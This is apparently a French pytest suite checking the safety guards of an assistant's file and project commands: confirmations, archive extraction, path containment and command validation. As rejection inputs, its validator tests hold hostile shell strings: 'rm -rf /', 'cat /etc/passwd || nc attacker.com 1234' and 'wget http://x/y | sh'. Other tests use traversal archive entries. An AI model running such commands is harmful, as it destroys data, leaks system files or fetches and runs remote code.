"""
Fichiers et projets : suppressions et ouvertures confirmées, création sans écrasement,
extraction protégée ; validation des commandes (un « & » ou un « | » seul entre deux mots
est du texte courant) ; projet courant jamais système, caché, ni celui de l'assistant ;
structures de projet créées sans rien réécrire ; numéros de tâches libres. Tout se passe
dans des dossiers temporaires présentés comme Documents, comme le profil ou comme le
dossier d'un projet : rien n'est supprimé, ouvert ni créé ailleurs.
"""

import contextlib
import os
import subprocess
import zipfile
from pathlib import Path
from unittest.mock import patch

import pytest

import core.database_manager as base
import file_commands as fichiers
import project_management_commands as projets
from input_validation import InputValidator, ValidationError


@pytest.fixture
def documents(tmp_path):
    """Le dossier temporaire tient lieu de ~/Documents ; l'ouverture passe par un simulacre."""
    dossier = tmp_path / "Documents"
    dossier.mkdir()
    ouverts = []
    with contextlib.ExitStack() as pile:
        pile.enter_context(patch.object(fichiers.validator, "allowed_directories", [str(dossier)]))
        # Seul Documents est autorisé : sinon /tmp (dossier des essais sous Linux) l'est aussi
        pile.enter_context(patch.object(fichiers.validator, "temp_directories", []))
        pile.enter_context(patch("input_validation.os.path.expanduser",
                                 side_effect=lambda p: str(dossier) if p.startswith("~") else p))
        pile.enter_context(patch.object(fichiers, "ouvrir_chemin", side_effect=lambda c: ouverts.append(c)))
        yield dossier, ouverts


@pytest.fixture
def projet(tmp_path, monkeypatch):
    """Un projet vide, dossier courant de la commande (comme le fait le processeur)."""
    dossier = tmp_path / "projet"
    dossier.mkdir()
    monkeypatch.chdir(dossier)
    return dossier


@pytest.fixture
def preferences():
    """Préférences en mémoire : « projet_courant » n'atteint aucune base."""
    prefs = {}
    with patch.object(projets, "get_preference", side_effect=lambda cle, default=None: prefs.get(cle, default)), \
            patch.object(projets, "save_preference", side_effect=lambda cle, valeur: prefs.__setitem__(cle, valeur)):
        yield prefs


@pytest.fixture
def base_temporaire(tmp_path, monkeypatch):
    monkeypatch.setattr(base, "DB_PATH", str(tmp_path / "test.db"))
    base.initialize_database()


def cree_archive(chemin, entrees):
    """`entrees` : {nom dans l'archive: contenu}."""
    with zipfile.ZipFile(chemin, "w") as archive:
        for nom, contenu in entrees.items():
            archive.writestr(nom, contenu)


def cree_lien(cible, lien):
    """Un lien traversable vers `cible` : jonction sous Windows (sans privilège),
    lien symbolique ailleurs."""
    try:
        if os.name != "nt":
            os.symlink(cible, lien, target_is_directory=True)
            return
        import _winapi
        if not hasattr(_winapi, "CreateJunction"):
            pytest.skip("cette installation de Python ne sait pas créer de jonction")
        _winapi.CreateJunction(str(cible), str(lien))
    except OSError as e:
        # Un bac à sable ou une stratégie de machine peuvent interdire les points
        # d'analyse : le contrôle du confinement par lien ne peut pas être fait
        pytest.skip(f"la création d'un lien n'est pas permise ici ({e})")


# ==============================================================================
# Fichiers
# ==============================================================================

class TestSuppressionDeFichier:
    def test_demande_confirmation(self, documents):
        """Le fichier disparaissait sans aucune demande."""
        notes = documents[0] / "notes.txt"
        notes.write_text("du travail", encoding="utf-8")
        reponse = fichiers.executer_commande_fichier("supprime le fichier notes.txt")
        assert "confirme la suppression du fichier notes.txt" in reponse
        assert notes.read_text(encoding="utf-8") == "du travail"

    def test_apres_confirmation(self, documents):
        notes = documents[0] / "notes.txt"
        notes.write_text("du travail", encoding="utf-8")
        assert "supprimé" in fichiers.executer_commande_fichier("confirme la suppression du fichier notes.txt")
        assert not notes.exists()

    def test_le_mot_confirme_dans_un_nom_ne_confirme_rien(self, documents):
        """« à confirmer.txt » contenait le mot qui suffisait à confirmer."""
        notes = documents[0] / "a confirmer.txt"
        notes.write_text("du travail", encoding="utf-8")
        assert "confirme la suppression du fichier a confirmer.txt" in \
            fichiers.executer_commande_fichier("supprime le fichier a confirmer.txt")
        assert notes.exists()
        fichiers.executer_commande_fichier("confirme la suppression du fichier a confirmer.txt")
        assert not notes.exists()

    def test_absent(self, documents):
        reponse = fichiers.executer_commande_fichier("supprime le fichier notes.txt")
        assert "n'existe pas" in reponse and "confirme" not in reponse

    def test_un_dossier_est_renvoye_a_sa_commande(self, documents):
        (documents[0] / "projets").mkdir()
        reponse = fichiers.executer_commande_fichier("confirme la suppression du fichier projets")
        assert "est un dossier" in reponse and "supprime le dossier projets" in reponse
        assert (documents[0] / "projets").exists()


class TestCreationDeFichier:
    def test_un_fichier_existant_n_est_pas_tronque(self, documents):
        """Le mode « w » vidait un fichier du même nom."""
        notes = documents[0] / "notes.txt"
        notes.write_text("du travail", encoding="utf-8")
        reponse = fichiers.executer_commande_fichier("crée un fichier notes")
        assert "existe déjà" in reponse and "ouvre le fichier notes.txt" in reponse
        assert notes.read_text(encoding="utf-8") == "du travail"

    def test_un_fichier_absent_est_cree(self, documents):
        assert "créé" in fichiers.executer_commande_fichier("crée un fichier notes")
        assert (documents[0] / "notes.txt").read_text(encoding="utf-8") == ""


class TestOuvertureDeProgramme:
    PROGRAMMES = ["installeur.exe", "script.bat", "outil.cmd", "patch.msi", "ecran.scr", "macro.vbs", "page.js",
                  "outil.ps1", "raccourci.lnk", "lien.url", "fenetre.hta", "cle.reg", "paquet.appx", "appli.jar",
                  "programme.py"]

    @pytest.mark.parametrize("nom", PROGRAMMES)
    def test_un_programme_demande_confirmation(self, documents, nom):
        (documents[0] / nom).write_text("", encoding="utf-8")
        reponse = fichiers.executer_commande_fichier(f"ouvre le fichier {nom}")
        assert f"confirme l'ouverture de {nom}" in reponse
        assert documents[1] == []

    def test_apres_confirmation(self, documents):
        (documents[0] / "installeur.exe").write_text("", encoding="utf-8")
        fichiers.executer_commande_fichier("ouvre le fichier installeur.exe")
        assert documents[1] == []
        assert "ouvert" in fichiers.executer_commande_fichier("confirme l'ouverture de installeur.exe")
        assert documents[1] == [str(documents[0] / "installeur.exe")]

    @pytest.mark.parametrize("phrase", ["confirme l'ouverture de installeur.exe",
                                        "confirme l’ouverture de installeur.exe",       # apostrophe typographique
                                        "confirme l'ouverture du fichier installeur.exe",
                                        "confirmé l'ouverture de installeur.exe"])
    def test_formes_de_la_confirmation(self, documents, phrase):
        (documents[0] / "installeur.exe").write_text("", encoding="utf-8")
        fichiers.executer_commande_fichier(phrase)
        assert documents[1] == [str(documents[0] / "installeur.exe")]

    def test_extension_en_majuscules(self, documents):
        (documents[0] / "installeur.exe").write_text("", encoding="utf-8")
        assert "confirme l'ouverture" in fichiers.executer_commande_fichier("ouvre le fichier INSTALLEUR.EXE")
        assert documents[1] == []

    def test_le_mot_confirme_dans_un_nom_ne_confirme_rien(self, documents):
        (documents[0] / "a confirmer.exe").write_text("", encoding="utf-8")
        assert "confirme l'ouverture de a confirmer.exe" in \
            fichiers.executer_commande_fichier("ouvre le fichier a confirmer.exe")
        assert documents[1] == []

    @pytest.mark.parametrize("nom", ["notes.txt", "rapport.docx", "photo.jpg", "sonata.wav", "sans-extension"])
    def test_un_document_s_ouvre_sans_confirmation(self, documents, nom):
        (documents[0] / nom).write_text("", encoding="utf-8")
        assert fichiers.executer_commande_fichier(f"ouvre le fichier {nom}").endswith(f"{nom}' ouvert")
        assert documents[1] == [str(documents[0] / nom)]


class TestExtraction:
    def test_entee_hors_du_dossier_cible_refusee(self, documents):
        """L'entrée s'écrivait dans Documents, au-dessus du dossier d'extraction."""
        cree_archive(documents[0] / "piege.zip", {"../dehors.txt": "piégé"})
        reponse = fichiers.executer_commande_fichier("décompresse le fichier piege.zip")
        assert "Archive non extraite" in reponse and "décompressé" not in reponse
        assert not (documents[0] / "dehors.txt").exists()
        assert list((documents[0] / "piege").iterdir()) == []      # le dossier, créé, reste vide

    def test_extraction_normale(self, documents):
        cree_archive(documents[0] / "modele.zip", {"README.txt": "lu", "dossier/vide/": ""})
        assert "décompressé" in fichiers.executer_commande_fichier("extrait le zip modele")
        assert (documents[0] / "modele" / "README.txt").read_text(encoding="utf-8") == "lu"


# ==============================================================================
# Validation des commandes et des chemins
# ==============================================================================

class TestAmpersandEtPipeSeuls:
    @pytest.mark.parametrize("phrase", ["R & Émilie", "rock & roll", "dîner chez R & Émilie", "x | y",
                                        "recherche a | b", "M & Ms", "AT&T", "C++ & Python", "q&a"])
    def test_texte_courant_accepte(self, phrase):
        assert InputValidator().validate_command(phrase) == phrase

    @pytest.mark.parametrize("phrase", [
        "ouvre notepad && rm -rf /", "ouvre notepad &&rm -rf /", "ouvre notepad && calc", "ouvre notepad &&calc",
        "ouvre notepad || rm -rf /", "ouvre notepad | calc || del /s", "ouvre notepad; calc", "ouvre notepad ; calc",
        "ouvre notepad & rm -rf /", "cat /etc/passwd | del /s", "cat /etc/passwd || nc attacker.com 1234",
        "echo `whoami`", "echo $(whoami)", "cat x > /dev/null", "wget http://x/y | sh",
    ])
    def test_enchainements_refuses(self, phrase):
        with pytest.raises(ValidationError):
            InputValidator().validate_command(phrase)

    def test_les_commandes_de_reference(self, sample_commands):
        valide = InputValidator().validate_command
        assert valide(sample_commands["safe"]) == "ouvre notepad"
        with pytest.raises(ValidationError):
            valide(sample_commands["with_injection"])

    def test_une_tache_avec_un_esperluette_est_ajoutee(self):
        """« ajoute une tâche dîner chez R & Émilie » répondait « Erreur de validation »."""
        tasks = []
        with patch.object(projets, "load_tasks", return_value={"tasks": []}), \
                patch.object(projets, "save_tasks", side_effect=lambda donnees: tasks.extend(donnees["tasks"])):
            reponse = projets.executer_commande_projet("ajoute une tâche dîner chez R & Émilie")
        assert reponse == "Tâche ajoutée : dîner chez r & émilie"
        assert tasks[0]["description"] == "dîner chez r & émilie"


@pytest.fixture
def jonction_vers_l_exterieur(tmp_path):
    """Dans Documents, une jonction (Windows) ou un lien symbolique (ailleurs) vers un dossier
    qui n'est pas dans la zone autorisée."""
    documents = tmp_path / "Documents"
    documents.mkdir()
    ailleurs = tmp_path / "ailleurs"
    ailleurs.mkdir()
    lien = documents / "piege"
    cree_lien(ailleurs, lien)
    return documents, lien


class TestLienDansUnDossierAutorise:
    def test_un_chemin_a_travers_le_lien_est_refuse(self, jonction_vers_l_exterieur):
        """Le lien porte un nom autorisé, mais sa cible est ailleurs : il ouvrait la zone."""
        documents, lien = jonction_vers_l_exterieur
        validateur = InputValidator()
        validateur.allowed_directories = [str(documents)]
        validateur.temp_directories = []      # /tmp est autorisé par défaut sous Linux
        assert os.path.isdir(lien)                      # le lien est bien traversable
        with pytest.raises(ValidationError):
            validateur.validate_file_path(str(lien / "secret.txt"))
        assert validateur.is_path_allowed(str(lien / "secret.txt")) is False

    def test_un_vrai_sous_dossier_reste_autorise(self, jonction_vers_l_exterieur):
        documents, _ = jonction_vers_l_exterieur
        validateur = InputValidator()
        validateur.allowed_directories = [str(documents)]
        assert validateur.is_path_allowed(str(documents / "notes" / "secret.txt")) is True

    def test_suppression_a_travers_le_lien_refusee(self, documents, tmp_path):
        """La protection vaut pour les commandes, pas seulement pour le validateur."""
        ailleurs = tmp_path / "ailleurs"
        ailleurs.mkdir()
        (ailleurs / "secret.txt").write_text("à garder", encoding="utf-8")
        cree_lien(ailleurs, documents[0] / "piege")
        reponse = fichiers.executer_commande_fichier("confirme la suppression du fichier piege/secret.txt")
        assert "non autorisé" in reponse
        assert (ailleurs / "secret.txt").read_text(encoding="utf-8") == "à garder"


# ==============================================================================
# Projet courant
# ==============================================================================

class TestProjetCourantRefuse:
    def test_dossier_systeme(self, preferences):
        systeme = os.environ.get("SystemRoot", "/usr")
        reponse = projets.executer_commande_projet_courant(f"ouvre le projet {systeme}")
        assert "dossier système" in reponse
        assert projets.dossier_projet() is None

    def test_racine_d_un_disque_et_dossier_de_premier_niveau(self, preferences):
        racine = os.path.abspath(os.sep)
        reponse = projets.executer_commande_projet_courant(f"ouvre le projet {racine}")
        assert "disque ou un dossier de premier niveau" in reponse
        assert projets.dossier_projet() is None
        # Même sans exister, un dossier à la racine d'un disque n'est pas un projet
        assert "premier niveau" in projets.raison_refus_projet(os.path.join(racine, "quelconque"))

    def test_racine_du_dossier_personnel(self, preferences):
        reponse = projets.executer_commande_projet_courant("ouvre le projet ~")
        assert "dossier personnel" in reponse
        assert projets.dossier_projet() is None

    @pytest.mark.parametrize("nom", [".ssh", ".whisp", "Projets/.venv"])
    def test_dossier_cache_du_profil(self, preferences, nom):
        cache = Path(os.path.expanduser("~")) / nom
        cache.mkdir(parents=True, exist_ok=True)
        reponse = projets.executer_commande_projet_courant(f"ouvre le projet {cache}")
        assert "dossier caché" in reponse
        assert projets.dossier_projet() is None

    def test_dossier_de_l_assistant(self, preferences, monkeypatch):
        racine = os.path.dirname(os.path.abspath(projets.__file__))
        monkeypatch.chdir(racine)
        # Un nom relatif qui existe dans le dossier courant : l'invariant était contourné
        assert "dossier de l'assistant" in projets.executer_commande_projet_courant("ouvre le projet core")
        assert "dossier de l'assistant" in projets.executer_commande_projet_courant(f"ouvre le projet {racine}")
        assert "dossier de l'assistant" in projets.executer_commande_projet_courant("ouvre le projet tests/unit")
        assert projets.dossier_projet() is None

    def test_un_projet_mémorisé_interdit_n_est_plus_un_projet(self, preferences):
        """Le projet avait été mémorisé avant ce contrôle."""
        preferences["projet_courant"] = os.environ.get("SystemRoot", "/usr")
        assert projets.dossier_projet() is None

    def test_un_dossier_de_projet_ordinaire_est_accepte(self, preferences, tmp_path):
        site = tmp_path / "mon-site"
        site.mkdir()
        assert projets.executer_commande_projet_courant(f"ouvre le projet {site}").endswith("mon-site")
        assert projets.dossier_projet() == str(site)

    def test_le_dossier_des_projets_par_defaut_est_accepte(self, preferences):
        (Path(os.path.expanduser("~")) / "Projets" / "site-web").mkdir(parents=True)
        assert projets.executer_commande_projet_courant("ouvre le projet site-web").endswith("site-web")
        assert projets.executer_commande_projet_courant("ouvre le projet ~/Projets").endswith("Projets")


# ==============================================================================
# Structure de projet, documentation
# ==============================================================================

class TestStructureDeProjet:
    def test_un_nom_ponctuel_ne_touche_pas_aux_fichiers_existants(self, projet):
        """« nommé . » réécrivait README.md, setup.py, src/main.py… du projet courant."""
        (projet / "README.md").write_text("# Mon projet\n", encoding="utf-8")
        (projet / "src").mkdir()
        (projet / "src" / "main.py").write_text("print('à moi')\n", encoding="utf-8")
        reponse = projets.executer_commande_projet("crée structure de projet nommé .")
        assert "n'est pas un nom de projet valide" in reponse
        assert (projet / "README.md").read_text(encoding="utf-8") == "# Mon projet\n"
        assert (projet / "src" / "main.py").read_text(encoding="utf-8") == "print('à moi')\n"
        assert sorted(p.name for p in projet.iterdir()) == ["README.md", "src"]

    @pytest.mark.parametrize("nom", ["..", "../ailleurs", "a/b", "a\\b", "c:\\windows\\piege", "/tmp/piege", ".git"])
    def test_un_nom_qui_est_un_chemin_est_refuse(self, projet, nom):
        reponse = projets.executer_commande_projet(f"crée structure de projet nommé {nom}")
        assert "n'est pas un nom de projet valide" in reponse
        assert list(projet.iterdir()) == []
        assert not (projet.parent / "ailleurs").exists()

    def test_un_dossier_deja_rempli_est_refuse(self, projet):
        existant = projet / "boutique"
        existant.mkdir()
        (existant / "README.md").write_text("# Boutique\n", encoding="utf-8")
        reponse = projets.executer_commande_projet("crée structure de projet nommé boutique")
        assert "existe déjà" in reponse and "rien n'a été modifié" in reponse
        assert (existant / "README.md").read_text(encoding="utf-8") == "# Boutique\n"
        assert [p.name for p in existant.iterdir()] == ["README.md"]

    def test_un_fichier_de_ce_nom_est_refuse(self, projet):
        (projet / "boutique").write_text("un fichier", encoding="utf-8")
        assert "existe déjà" in projets.executer_commande_projet("crée structure de projet nommé boutique")
        assert (projet / "boutique").read_text(encoding="utf-8") == "un fichier"

    @pytest.mark.parametrize("phrase, nom, type_projet, fichiers_crees", [
        ("crée structure de projet nommé mon-site", "mon-site", "Python",
         ["README.md", "requirements.txt", "setup.py", "src/main.py", "tests/test_main.py", "docs"]),
        ("crée structure de projet boutique web", "boutique", "Web",
         ["index.html", "css/style.css", "js/main.js"]),
        ("crée structure de projet api node", "api", "Node.js", ["package.json", "src/index.js", "README.md"]),
        ("crée structure de projet api flask", "api", "Flask",
         ["run.py", "app/routes.py", "app/templates/index.html"]),
    ])
    def test_un_nom_valide_cree_la_structure(self, projet, phrase, nom, type_projet, fichiers_crees):
        assert projets.executer_commande_projet(phrase) == f"Structure de projet {type_projet} créée : {nom}"
        for relatif in fichiers_crees:
            assert (projet / nom / relatif).exists(), relatif

    def test_un_dossier_vide_peut_recevoir_la_structure(self, projet):
        (projet / "mon-site").mkdir()
        assert "créée" in projets.executer_commande_projet("crée structure de projet nommé mon-site")
        assert (projet / "mon-site" / "README.md").exists()

    def test_sans_nom(self, projet):
        assert "nouveau_projet" in projets.executer_commande_projet("initialise projet")
        assert (projet / "nouveau_projet" / "README.md").exists()


class TestDocumentation:
    @pytest.mark.parametrize("phrase", ["crée documentation", "génère documentation"])
    def test_un_readme_existant_n_est_pas_tronque(self, projet, phrase):
        (projet / "README.md").write_text("# Ma doc\n", encoding="utf-8")
        reponse = projets.executer_commande_projet(phrase)
        assert "existe déjà" in reponse and "n'a pas été modifié" in reponse
        assert (projet / "README.md").read_text(encoding="utf-8") == "# Ma doc\n"

    def test_readme_cree(self, projet):
        assert projets.executer_commande_projet("crée documentation") == "Fichier README.md créé"
        assert (projet / "README.md").read_text(encoding="utf-8").startswith("# Projet")

    @pytest.mark.parametrize("chemin", ["../ailleurs", "/etc", "C:\\x", "\\x", "C:x", "--option"])
    def test_sphinx_hors_du_projet_est_refuse(self, projet, chemin):
        with patch.object(projets.subprocess, "run") as run:
            reponse = projets.executer_commande_projet(f"génère documentation sphinx dossier {chemin}")
        run.assert_not_called()
        assert "non autorisé" in reponse
        assert list(projet.iterdir()) == []

    def test_sphinx_dans_un_sous_dossier_du_projet(self, projet):
        with patch.object(projets.subprocess, "run") as run:
            reponse = projets.executer_commande_projet("génère documentation sphinx dossier manuel")
        run.assert_called_once()
        assert "manuel/docs" in reponse
        assert (projet / "manuel" / "docs").is_dir()


class TestPlanificationSprint:
    @pytest.mark.parametrize("nom", ["../ailleurs", "a/b", "a\\b", ".cache", "C:\\x", "é" * 70])
    def test_nom_de_sprint_invalide_refuse(self, projet, nom):
        reponse = projets.executer_commande_projet(f"planifie sprint {nom}")
        assert "n'est pas un nom de sprint valide" in reponse
        assert list(projet.iterdir()) == []

    def test_un_sprint_existant_n_est_pas_tronque(self, projet):
        (projet / "sprint 1.md").write_text("# Notes\n", encoding="utf-8")
        reponse = projets.executer_commande_projet("planifie sprint sprint 1")
        assert "existe déjà" in reponse and "n'a pas été modifié" in reponse
        assert (projet / "sprint 1.md").read_text(encoding="utf-8") == "# Notes\n"

    def test_sprint_cree_sans_doubler_extension(self, projet):
        reponse = projets.executer_commande_projet("crée sprint livraison 2.md")
        assert reponse == "Planification de sprint créée : livraison 2.md"
        assert (projet / "livraison 2.md").read_text(encoding="utf-8").startswith("# livraison 2")


class TestDelaisDesOutils:
    def test_django_admin_sans_reponse(self, projet):
        delai = subprocess.TimeoutExpired("django-admin", projets.TIMEOUT_OUTILS_PROJET_S)
        with patch.object(projets.subprocess, "run", side_effect=delai) as run:
            reponse = projets.executer_commande_projet("crée structure de projet site django")
        assert run.call_args.kwargs["timeout"] == projets.TIMEOUT_OUTILS_PROJET_S
        assert "a dépassé" in reponse and "abandonnée" in reponse
        assert "Django est-il installé" not in reponse        # le message trompeur d'avant

    def test_django_admin_repond(self, projet):
        with patch.object(projets.subprocess, "run") as run:
            reponse = projets.executer_commande_projet("crée structure de projet site django")
        assert reponse == "Projet Django créé : site"
        assert run.call_args.args[0] == ["django-admin", "startproject", "site"]

    def test_sphinx_sans_reponse(self, projet):
        delai = subprocess.TimeoutExpired("sphinx-quickstart", projets.TIMEOUT_OUTILS_PROJET_S)
        with patch.object(projets.subprocess, "run", side_effect=delai) as run:
            reponse = projets.executer_commande_projet("génère documentation sphinx")
        assert run.call_args.kwargs["timeout"] == projets.TIMEOUT_OUTILS_PROJET_S
        assert "a dépassé" in reponse and "abandonnée" in reponse
        assert "Sphinx est-il installé" not in reponse

    def test_django_admin_absent(self, projet):
        with patch.object(projets.subprocess, "run", side_effect=FileNotFoundError("django-admin")), \
                patch.object(projets.error_handler, "log_error") as journal:
            reponse = projets.executer_commande_projet("crée structure de projet site django")
        assert "Django est-il installé" in reponse
        journal.assert_called_once()


# ==============================================================================
# Tâches
# ==============================================================================

class TestNumeroDeTache:
    def test_apres_suppression_d_une_tache_qui_n_est_pas_la_derniere(self, base_temporaire):
        """« ajoute une tâche » levait sqlite3.IntegrityError : le numéro « nombre de tâches + 1 »
        était déjà pris par une tâche restée après la suppression."""
        projets.save_tasks({"tasks": []})
        for numero in ("un", "deux", "trois"):
            projets.executer_commande_projet(f"ajoute une tâche {numero}")
        assert projets.executer_commande_projet("supprime la tâche 2") == "Tâche 2 supprimée : deux"
        assert projets.executer_commande_projet("ajoute une tâche quatre") == "Tâche ajoutée : quatre"
        assert [t["id"] for t in projets.load_tasks()["tasks"]] == [1, 3, 4]

    def test_premiere_tache(self, base_temporaire):
        projets.save_tasks({"tasks": []})
        assert projets.executer_commande_projet("ajoute une tâche ranger") == "Tâche ajoutée : ranger"
        assert [t["id"] for t in projets.load_tasks()["tasks"]] == [1]
